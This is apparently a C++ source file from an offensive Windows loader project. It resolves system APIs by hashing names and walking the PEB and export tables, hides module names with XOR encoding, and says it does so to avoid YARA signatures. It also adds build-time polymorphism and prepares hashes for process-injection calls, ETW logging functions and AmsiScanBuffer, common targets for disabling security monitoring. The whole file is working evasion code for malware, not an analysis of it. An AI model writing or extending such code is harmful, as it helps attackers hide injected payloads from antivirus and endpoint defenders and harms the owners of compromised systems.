#include "ApiHashing.h"
#include "Structs.h"
#include "Common.h"
#include <intrin.h>

#define RTIME_HASHA( API ) HashStringDjb2A((const char*) API)       // Calling HashStringDjb2A
#define RTIME_HASHW( API ) HashStringDjb2W((const wchar_t*) API)    // Calling HashStringDjb2W
#define CTIME_HASHA( API ) constexpr auto API##_Rotr32A = HashStringDjb2A((const char*) #API);
#define CTIME_HASHW( API ) constexpr auto API##_Rotr32W = HashStringDjb2W((const wchar_t*) L#API);

/* =========================================================================
 *  String hashing using Djb2 algorithm
 * ========================================================================= */

 // Deterministic compile-time seed derived from __TIME__; it is not random.
constexpr int RandomCompileTimeSeed(void)
{
    return '0' * -40271 +
        __TIME__[7] * 1 +
        __TIME__[6] * 10 +
        __TIME__[4] * 60 +
        __TIME__[3] * 600 +
        __TIME__[1] * 3600 +
        __TIME__[0] * 36000;
};

// Compile-time seed from __TIME__ (1-second resolution): identical for builds
// in the same second or when this TU is not recompiled. Range [1,254]: a zero
// seed would collide with the empty/NULL hash, not break single-char hashing.
constexpr auto DJB2_SEED = (RandomCompileTimeSeed() % 0xFE) + 1;

extern "C" constexpr DWORD HashStringDjb2A(const char* String) {
    DWORD Hash = DJB2_SEED;
    INT c = 0;

    if (!String) return 0;

    while ((c = *String++)) {
        Hash = ((Hash << 5) + Hash) + c;
    }
    return Hash;
}

extern "C" constexpr DWORD HashStringDjb2W(const wchar_t* String) {
    DWORD Hash = DJB2_SEED;
    INT c = 0;

    if (!String) return 0;

    while ((c = *String++)) {
        if (c >= L'a' && c <= L'z') {
            c -= (L'a' - L'A');
        }
        Hash = ((Hash << 5) + Hash) + c;
    }
    return Hash;
}

/* =========================================================================
 *  C-linkage runtime wrappers for hash functions
 *  Non-constexpr — guaranteed to be emitted as linkable symbols.
 *  Used by .c translation units (e.g. Syscalls.c) that cannot use constexpr.
 * ========================================================================= */

extern "C" DWORD Djb2HashA(const char* String) {
    return HashStringDjb2A(String);
}

extern "C" DWORD Djb2HashW(const wchar_t* String) {
    return HashStringDjb2W(String);
}

/* =========================================================================
 *  Resolving module handle from PEB LDR
 * ========================================================================= */

HMODULE GetModuleHandleH(DWORD dwModuleHash) {
#if defined(_M_X64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif

    PPEB_LDR_DATA pLdr = pPeb->Ldr;
    PLIST_ENTRY pListHead = &pLdr->InMemoryOrderModuleList;
#if (POLY_SEED & 1)
    PLIST_ENTRY pEntry = pListHead->Blink;
#define POLY_LDR_NEXT(e) ((e)->Blink)
#else
    PLIST_ENTRY pEntry = pListHead->Flink;
#define POLY_LDR_NEXT(e) ((e)->Flink)
#endif

    while (pEntry != pListHead) {
        PLDR_DATA_TABLE_ENTRY pModule = CONTAINING_RECORD(pEntry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        
        if (pModule->BaseDllName.Buffer) {
            DWORD dwHash = HashStringDjb2W(pModule->BaseDllName.Buffer);
            if (dwHash == dwModuleHash) {
                return (HMODULE)pModule->DllBase;
            }
        }
        pEntry = POLY_LDR_NEXT(pEntry);
    }
#undef POLY_LDR_NEXT
    
    return NULL;
}

/* =========================================================================
 *  Resolving function address from module's IMAGE_EXPORT_DIRECTORY table
 *
 *  Forwarded exports (kernel32!ExitThread -> NTDLL.RtlExitUserThread etc.):
 *  the EAT entry points INTO the export directory at a "MODULE.Function"
 *  string instead of code.  Returning that RVA as-is makes the caller
 *  execute ASCII — so forwarders are followed: the module part is hashed
 *  (wide Djb2, same as GetModuleHandleH's PEB walk), the function part is
 *  matched by exact name in the target module's EAT. API-set contracts
 *  (api-ms-win-* / ext-ms-*) are virtual: they are mapped with LoadLibraryW
 *  and resolved through GetProcAddress on the API-set handle; other
 *  forwarder targets must already be in the PEB or the caller soft-fails.
 * ========================================================================= */

/* Exact-name EAT walk — used after following a forwarder, where the target
 * function name differs from the originally requested (hashed) name. */
static FARPROC GetProcByNameA(HMODULE hModule, const char* pName) {
    PBYTE pBase = (PBYTE)hModule;
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    IMAGE_DATA_DIRECTORY ExportDir = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!ExportDir.Size || !ExportDir.VirtualAddress) return NULL;

    PIMAGE_EXPORT_DIRECTORY pExport = (PIMAGE_EXPORT_DIRECTORY)(pBase + ExportDir.VirtualAddress);
    PDWORD pAddrOfFunctions = (PDWORD)(pBase + pExport->AddressOfFunctions);
    PDWORD pAddrOfNames     = (PDWORD)(pBase + pExport->AddressOfNames);
    PWORD  pAddrOfOrdinals  = (PWORD)(pBase + pExport->AddressOfNameOrdinals);

    for (DWORD i = 0; i < pExport->NumberOfNames; i++) {
        const char* en = (const char*)(pBase + pAddrOfNames[i]);
        const char* fn = pName;
        while (*en && *fn && *en == *fn) { en++; fn++; }
        if (*en == *fn)
            return (FARPROC)(pBase + pAddrOfFunctions[pAddrOfOrdinals[i]]);
    }
    return NULL;
}

static FARPROC ResolveForwarder(const char* pFwdString) {
    /* "MODULE.Function" — module part has no extension; append ".dll". */
    char   modA[96];
    wchar_t modW[96];
    int m = 0;
    const char* p = pFwdString;
    while (*p && *p != '.' && m < 90) modA[m++] = *p++;
    if (*p != '.') return NULL;
    p++;
    modA[m++] = '.'; modA[m++] = 'd'; modA[m++] = 'l'; modA[m++] = 'l';
    modA[m] = '\0';
    for (int i = 0; i <= m; i++) modW[i] = (wchar_t)(unsigned char)modA[i];

    int isApiSet = custom_is_api_set(modA);

    HMODULE hTarget = GetModuleHandleH(HashStringDjb2W(modW));

    /* API-set contracts are virtual: they are not in PEB LDR. LoadLibraryW
     * maps the contract to its host (KERNELBASE/KERNEL32/...), and
     * GetProcAddress performs the schema resolution; walking the host's EAT
     * would loop on the same forwarder. */
    if (!hTarget && isApiSet) {
        typedef HMODULE (WINAPI *pfnLoadLibraryW_t)(LPCWSTR);
        HMODULE hK32 = GetModuleHandleH(g_Hash_kernel32);
        pfnLoadLibraryW_t pLLW = hK32
            ? (pfnLoadLibraryW_t)GetProcAddressH(hK32, g_Hash_LoadLibraryW)
            : NULL;
        if (pLLW) hTarget = pLLW(modW);
    }
    if (!hTarget) return NULL;

    if (isApiSet) {
        typedef FARPROC (WINAPI *pfnGetProcAddress_t)(HMODULE, LPCSTR);
        HMODULE hK32 = GetModuleHandleH(g_Hash_kernel32);
        pfnGetProcAddress_t pGPA = hK32
            ? (pfnGetProcAddress_t)GetProcAddressH(hK32, g_Hash_GetProcAddress)
            : NULL;
        if (!pGPA) return NULL;
        if (*p == '#') {
            DWORD ord = 0;
            p++;
            while (*p >= '0' && *p <= '9') { ord = ord * 10 + (DWORD)(*p - '0'); p++; }
            return pGPA(hTarget, (LPCSTR)(ULONG_PTR)ord);
        }
        return pGPA(hTarget, p);
    }

    if (*p == '#') return NULL;   /* ordinal forwarders not needed by our set */
    return GetProcByNameA(hTarget, p);
}

FARPROC GetProcAddressH(HMODULE hModule, DWORD dwApiHash) {
#if (POLY_SEED & 16)
    __nop(); __nop(); __nop(); __nop();
#endif
    if (!hModule) return NULL;

    PBYTE pBase = (PBYTE)hModule;
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;

    if (pDos->e_magic != IMAGE_DOS_SIGNATURE)
        return NULL;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE)
        return NULL;

    IMAGE_DATA_DIRECTORY ExportDir = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (ExportDir.Size == 0 || ExportDir.VirtualAddress == 0)
        return NULL;

    PIMAGE_EXPORT_DIRECTORY pExport = (PIMAGE_EXPORT_DIRECTORY)(pBase + ExportDir.VirtualAddress);

    PDWORD pAddrOfFunctions  = (PDWORD)(pBase + pExport->AddressOfFunctions);
    PDWORD pAddrOfNames      = (PDWORD)(pBase + pExport->AddressOfNames);
    PWORD  pAddrOfOrdinals   = (PWORD)(pBase + pExport->AddressOfNameOrdinals);

    for (DWORD i = 0; i < pExport->NumberOfNames; i++) {
        char* pFuncName = (char*)(pBase + pAddrOfNames[i]);

        DWORD dwHash = RTIME_HASHA(pFuncName);
        if (dwHash == dwApiHash) {
            DWORD frva = pAddrOfFunctions[pAddrOfOrdinals[i]];
            if (frva >= ExportDir.VirtualAddress &&
                frva <  ExportDir.VirtualAddress + ExportDir.Size) {
                return ResolveForwarder((const char*)(pBase + frva));
            }
            return (FARPROC)(pBase + frva);
        }
    }

    return NULL;
}

extern "C" {
    DWORD g_Hash_ntdll = 0;
    DWORD g_Hash_kernel32 = 0;
	DWORD g_Hash_kernelbase = 0;
    DWORD g_Hash_ZwCreateSection = 0;
    DWORD g_Hash_ZwMapViewOfSection = 0;
    DWORD g_Hash_ZwUnmapViewOfSection = 0;
    DWORD g_Hash_ZwClose = 0;
    DWORD g_Hash_ZwOpenSection = 0;
    DWORD g_Hash_ZwCreateThreadEx = 0;
    DWORD g_Hash_ZwQueryInformationProcess = 0;
    DWORD g_Hash_ZwWriteVirtualMemory = 0;
    DWORD g_Hash_ZwResumeThread = 0;
    DWORD g_Hash_ZwAllocateVirtualMemory = 0;
    DWORD g_Hash_ZwFreeVirtualMemory = 0;
    DWORD g_Hash_ZwFlushInstructionCache = 0;
    DWORD g_Hash_ZwProtectVirtualMemory = 0;
    DWORD g_Hash_FindResourceW = 0;
    DWORD g_Hash_LoadResource = 0;
    DWORD g_Hash_LockResource = 0;
    DWORD g_Hash_SizeofResource = 0;
    DWORD g_Hash_VirtualAlloc = 0;
    DWORD g_Hash_VirtualFree = 0;
    DWORD g_Hash_RtlDecompressBuffer = 0;
    DWORD g_Hash_ExitProcess = 0;
    DWORD g_Hash_ZwQueueApcThread = 0;
    DWORD g_Hash_EtwEventWrite    = 0;
    DWORD g_Hash_EtwEventWriteEx = 0;
    DWORD g_Hash_EtwEventWriteFull = 0;
    DWORD g_Hash_EtwEventWriteString = 0;
    DWORD g_Hash_EtwEventWriteTransfer = 0;
    DWORD g_Hash_EtwEventWriteNoRegistration = 0;
    DWORD g_Hash_ExitThread       = 0;
    DWORD g_Hash_CreateSemaphoreA        = 0;
    DWORD g_Hash_CloseHandle             = 0;
    DWORD g_Hash_GetLastError            = 0;
    DWORD g_Hash_GetTickCount64          = 0;
    DWORD g_Hash_GetSystemInfo           = 0;
    DWORD g_Hash_RtlComputeCrc32         = 0;
    DWORD g_Hash_Sleep                   = 0;
    DWORD g_Hash_user32                  = 0;   /* module — wide-char hash, set at runtime */
    DWORD g_Hash_GetSystemMetrics        = 0;
    DWORD g_Hash_advapi32                = 0;   /* module — wide-char hash, set at runtime */
    DWORD g_Hash_RegOpenKeyExA           = 0;
    DWORD g_Hash_RegQueryInfoKeyA        = 0;
    DWORD g_Hash_RegCloseKey             = 0;
    DWORD g_Hash_LoadLibraryW            = 0;
    DWORD g_Hash_GetProcAddress          = 0;
    DWORD g_Hash_CreateFileW             = 0;
    DWORD g_Hash_GetSystemDirectoryW     = 0;
    DWORD g_Hash_RtlUserThreadStart      = 0;
    DWORD g_Hash_RtlAddFunctionTable     = 0;
    DWORD g_Hash_AllocConsole            = 0;
    DWORD g_Hash_GetConsoleWindow        = 0;
    DWORD g_Hash_ShowWindow              = 0;
    DWORD g_Hash_SetStdHandle            = 0;
    DWORD g_Hash_EnumResourceNamesW      = 0;
    DWORD g_Hash_amsi                    = 0;   /* module — wide-char hash, set at runtime */
    DWORD g_Hash_AmsiScanBuffer          = 0;
    DWORD g_Hash_SetProcessMitigationPolicy = 0;
} // extern "C"

CTIME_HASHA(ZwCreateSection)           // ZwCreateSection_Rotr32A
CTIME_HASHA(ZwMapViewOfSection)        // ZwMapViewOfSection_Rotr32A
CTIME_HASHA(ZwUnmapViewOfSection)      // ZwUnmapViewOfSection_Rotr32A
CTIME_HASHA(ZwClose)                   // ZwClose_Rotr32A
CTIME_HASHA(ZwOpenSection)             // ZwOpenSection_Rotr32A
CTIME_HASHA(ZwCreateThreadEx)          // ZwCreateThreadEx_Rotr32A
CTIME_HASHA(ZwQueryInformationProcess) // ZwQueryInformationProcess_Rotr32A
CTIME_HASHA(ZwWriteVirtualMemory)      // ZwWriteVirtualMemory_Rotr32A
CTIME_HASHA(ZwResumeThread)            // ZwResumeThread_Rotr32A
CTIME_HASHA(ZwAllocateVirtualMemory)   // ZwAllocateVirtualMemory_Rotr32A
CTIME_HASHA(ZwFreeVirtualMemory)       // ZwFreeVirtualMemory_Rotr32A
CTIME_HASHA(ZwFlushInstructionCache)   // ZwFlushInstructionCache_Rotr32A
CTIME_HASHA(ZwProtectVirtualMemory)    // ZwProtectVirtualMemory_Rotr32A
CTIME_HASHA(LoadResource)              // LoadResource_Rotr32A
CTIME_HASHA(LockResource)              // LockResource_Rotr32A
CTIME_HASHA(SizeofResource)            // SizeofResource_Rotr32A
CTIME_HASHA(VirtualAlloc)              // VirtualAlloc_Rotr32A
CTIME_HASHA(VirtualFree)               // VirtualFree_Rotr32A
CTIME_HASHA(RtlDecompressBuffer)       // RtlDecompressBuffer_Rotr32A
CTIME_HASHA(ExitProcess)               // ExitProcess_Rotr32A
CTIME_HASHA(FindResourceW)             // FindResourceW_Rotr32A
CTIME_HASHA(ZwQueueApcThread)          // ZwQueueApcThread_Rotr32A
CTIME_HASHA(EtwEventWrite)             // EtwEventWrite_Rotr32A
CTIME_HASHA(EtwEventWriteEx)           // EtwEventWriteEx_Rotr32A
CTIME_HASHA(EtwEventWriteFull)         // EtwEventWriteFull_Rotr32A
CTIME_HASHA(EtwEventWriteString)       // EtwEventWriteString_Rotr32A
CTIME_HASHA(EtwEventWriteTransfer)     // EtwEventWriteTransfer_Rotr32A
CTIME_HASHA(EtwEventWriteNoRegistration) // EtwEventWriteNoRegistration_Rotr32A
CTIME_HASHA(ExitThread)                // ExitThread_Rotr32A
CTIME_HASHA(CreateSemaphoreA)          // CreateSemaphoreA_Rotr32A
CTIME_HASHA(CloseHandle)               // CloseHandle_Rotr32A
CTIME_HASHA(GetLastError)              // GetLastError_Rotr32A
CTIME_HASHA(GetTickCount64)            // GetTickCount64_Rotr32A
CTIME_HASHA(GetSystemInfo)             // GetSystemInfo_Rotr32A
CTIME_HASHA(RtlComputeCrc32)           // RtlComputeCrc32_Rotr32A
CTIME_HASHA(Sleep)                     // Sleep_Rotr32A
CTIME_HASHA(GetSystemMetrics)          // GetSystemMetrics_Rotr32A
CTIME_HASHA(RegOpenKeyExA)             // RegOpenKeyExA_Rotr32A
CTIME_HASHA(RegQueryInfoKeyA)          // RegQueryInfoKeyA_Rotr32A
CTIME_HASHA(RegCloseKey)               // RegCloseKey_Rotr32A
CTIME_HASHA(LoadLibraryW)                 // LoadLibraryW_Rotr32A
CTIME_HASHA(GetProcAddress)               // GetProcAddress_Rotr32A
CTIME_HASHA(CreateFileW)               // CreateFileW_Rotr32A
CTIME_HASHA(GetSystemDirectoryW)       // GetSystemDirectoryW_Rotr32A
CTIME_HASHA(RtlUserThreadStart)        // RtlUserThreadStart_Rotr32A
CTIME_HASHA(RtlAddFunctionTable)       // RtlAddFunctionTable_Rotr32A
CTIME_HASHA(AllocConsole)              // AllocConsole_Rotr32A
CTIME_HASHA(GetConsoleWindow)          // GetConsoleWindow_Rotr32A
CTIME_HASHA(ShowWindow)                // ShowWindow_Rotr32A
CTIME_HASHA(SetStdHandle)              // SetStdHandle_Rotr32A
CTIME_HASHA(EnumResourceNamesW)        // EnumResourceNamesW_Rotr32A
CTIME_HASHA(AmsiScanBuffer)            // AmsiScanBuffer_Rotr32A
CTIME_HASHA(SetProcessMitigationPolicy) // SetProcessMitigationPolicy_Rotr32A

/* =========================================================================
 *  Module names — XOR-encoded (key 0x5A, same convention as the k_dll_* pool
 *  in ModuleStomping.c).  Wide literals such as L"ntdll.dll" land in .rdata
 *  byte-identical in every build, which is a YARA anchor; the tables below
 *  decode to the same text on the stack and hash to the same values.
 * ========================================================================= */
#define MODNAME_XOR_KEY 0x5Au

static const BYTE k_name_ntdll[]      = {0x34,0x2E,0x3E,0x36,0x36,0x74,0x3E,0x36,0x36};                         /* ntdll.dll      */
static const BYTE k_name_kernel32[]   = {0x31,0x3F,0x28,0x34,0x3F,0x36,0x69,0x68,0x74,0x3E,0x36,0x36};               /* kernel32.dll   */
static const BYTE k_name_kernelbase[] = {0x31,0x3F,0x28,0x34,0x3F,0x36,0x38,0x3B,0x29,0x3F,0x74,0x3E,0x36,0x36};     /* kernelbase.dll */
static const BYTE k_name_user32[]     = {0x2F,0x29,0x3F,0x28,0x69,0x68,0x74,0x3E,0x36,0x36};                        /* user32.dll     */
static const BYTE k_name_advapi32[]   = {0x3B,0x3E,0x2C,0x3B,0x2A,0x33,0x69,0x68,0x74,0x3E,0x36,0x36};               /* advapi32.dll   */
static const BYTE k_name_amsi[]       = {0x3B,0x37,0x29,0x33,0x74,0x3E,0x36,0x36};                                  /* amsi.dll       */

static DWORD HashModuleNameEnc(const BYTE* enc, int len) {
    wchar_t name[32]; /* longest entry is 14 chars */
    for (int i = 0; i < len; i++) name[i] = (wchar_t)(enc[i] ^ MODNAME_XOR_KEY);
    name[len] = L'\0';
    return HashStringDjb2W(name);
}

void ApiHashing_InitHashes(void) {
    /* Module names use the wide-char hasher — must match GetModuleHandleH's
     * PEB LDR walk which hashes BaseDllName (a UNICODE_STRING). */
    g_Hash_ntdll = HashModuleNameEnc(k_name_ntdll, (int)sizeof(k_name_ntdll));
    g_Hash_kernel32 = HashModuleNameEnc(k_name_kernel32, (int)sizeof(k_name_kernel32));
	g_Hash_kernelbase = HashModuleNameEnc(k_name_kernelbase, (int)sizeof(k_name_kernelbase));
    g_Hash_user32 = HashModuleNameEnc(k_name_user32, (int)sizeof(k_name_user32));
    g_Hash_advapi32 = HashModuleNameEnc(k_name_advapi32, (int)sizeof(k_name_advapi32));
    g_Hash_ZwCreateSection = ZwCreateSection_Rotr32A;
    g_Hash_ZwMapViewOfSection = ZwMapViewOfSection_Rotr32A;
    g_Hash_ZwUnmapViewOfSection = ZwUnmapViewOfSection_Rotr32A;
    g_Hash_ZwClose = ZwClose_Rotr32A;
	g_Hash_ZwOpenSection = ZwOpenSection_Rotr32A;
	g_Hash_ZwCreateThreadEx = ZwCreateThreadEx_Rotr32A;
	g_Hash_ZwQueryInformationProcess = ZwQueryInformationProcess_Rotr32A;
	g_Hash_ZwWriteVirtualMemory = ZwWriteVirtualMemory_Rotr32A;
	g_Hash_ZwResumeThread = ZwResumeThread_Rotr32A;
	g_Hash_ZwAllocateVirtualMemory = ZwAllocateVirtualMemory_Rotr32A;
	g_Hash_ZwFreeVirtualMemory = ZwFreeVirtualMemory_Rotr32A;
	g_Hash_ZwFlushInstructionCache = ZwFlushInstructionCache_Rotr32A;
	g_Hash_ZwProtectVirtualMemory = ZwProtectVirtualMemory_Rotr32A;
	g_Hash_LoadResource = LoadResource_Rotr32A;
	g_Hash_LockResource = LockResource_Rotr32A;
	g_Hash_SizeofResource = SizeofResource_Rotr32A;
	g_Hash_VirtualAlloc = VirtualAlloc_Rotr32A;
	g_Hash_VirtualFree = VirtualFree_Rotr32A;
	g_Hash_RtlDecompressBuffer = RtlDecompressBuffer_Rotr32A;
    g_Hash_FindResourceW = FindResourceW_Rotr32A;
    g_Hash_ExitProcess = ExitProcess_Rotr32A;
    g_Hash_ZwQueueApcThread = ZwQueueApcThread_Rotr32A;
    g_Hash_EtwEventWrite    = EtwEventWrite_Rotr32A;
    g_Hash_EtwEventWriteEx = EtwEventWriteEx_Rotr32A;
    g_Hash_EtwEventWriteFull = EtwEventWriteFull_Rotr32A;
    g_Hash_EtwEventWriteString = EtwEventWriteString_Rotr32A;
    g_Hash_EtwEventWriteTransfer = EtwEventWriteTransfer_Rotr32A;
    g_Hash_EtwEventWriteNoRegistration = EtwEventWriteNoRegistration_Rotr32A;
    g_Hash_ExitThread       = ExitThread_Rotr32A;
    g_Hash_CreateSemaphoreA        = CreateSemaphoreA_Rotr32A;
    g_Hash_CloseHandle             = CloseHandle_Rotr32A;
    g_Hash_GetLastError            = GetLastError_Rotr32A;
    g_Hash_GetTickCount64          = GetTickCount64_Rotr32A;
    g_Hash_GetSystemInfo           = GetSystemInfo_Rotr32A;
    g_Hash_RtlComputeCrc32         = RtlComputeCrc32_Rotr32A;
    g_Hash_Sleep                   = Sleep_Rotr32A;
    g_Hash_GetSystemMetrics        = GetSystemMetrics_Rotr32A;
    g_Hash_RegOpenKeyExA           = RegOpenKeyExA_Rotr32A;
    g_Hash_RegQueryInfoKeyA        = RegQueryInfoKeyA_Rotr32A;
    g_Hash_RegCloseKey             = RegCloseKey_Rotr32A;
    g_Hash_LoadLibraryW            = LoadLibraryW_Rotr32A;
    g_Hash_GetProcAddress          = GetProcAddress_Rotr32A;
    g_Hash_CreateFileW             = CreateFileW_Rotr32A;
    g_Hash_GetSystemDirectoryW     = GetSystemDirectoryW_Rotr32A;
    g_Hash_RtlUserThreadStart      = RtlUserThreadStart_Rotr32A;
    g_Hash_RtlAddFunctionTable     = RtlAddFunctionTable_Rotr32A;
    g_Hash_AllocConsole            = AllocConsole_Rotr32A;
    g_Hash_GetConsoleWindow        = GetConsoleWindow_Rotr32A;
    g_Hash_ShowWindow              = ShowWindow_Rotr32A;
    g_Hash_SetStdHandle            = SetStdHandle_Rotr32A;
    g_Hash_EnumResourceNamesW      = EnumResourceNamesW_Rotr32A;
    g_Hash_amsi                    = HashModuleNameEnc(k_name_amsi, (int)sizeof(k_name_amsi));
    g_Hash_AmsiScanBuffer          = AmsiScanBuffer_Rotr32A;
    g_Hash_SetProcessMitigationPolicy = SetProcessMitigationPolicy_Rotr32A;
}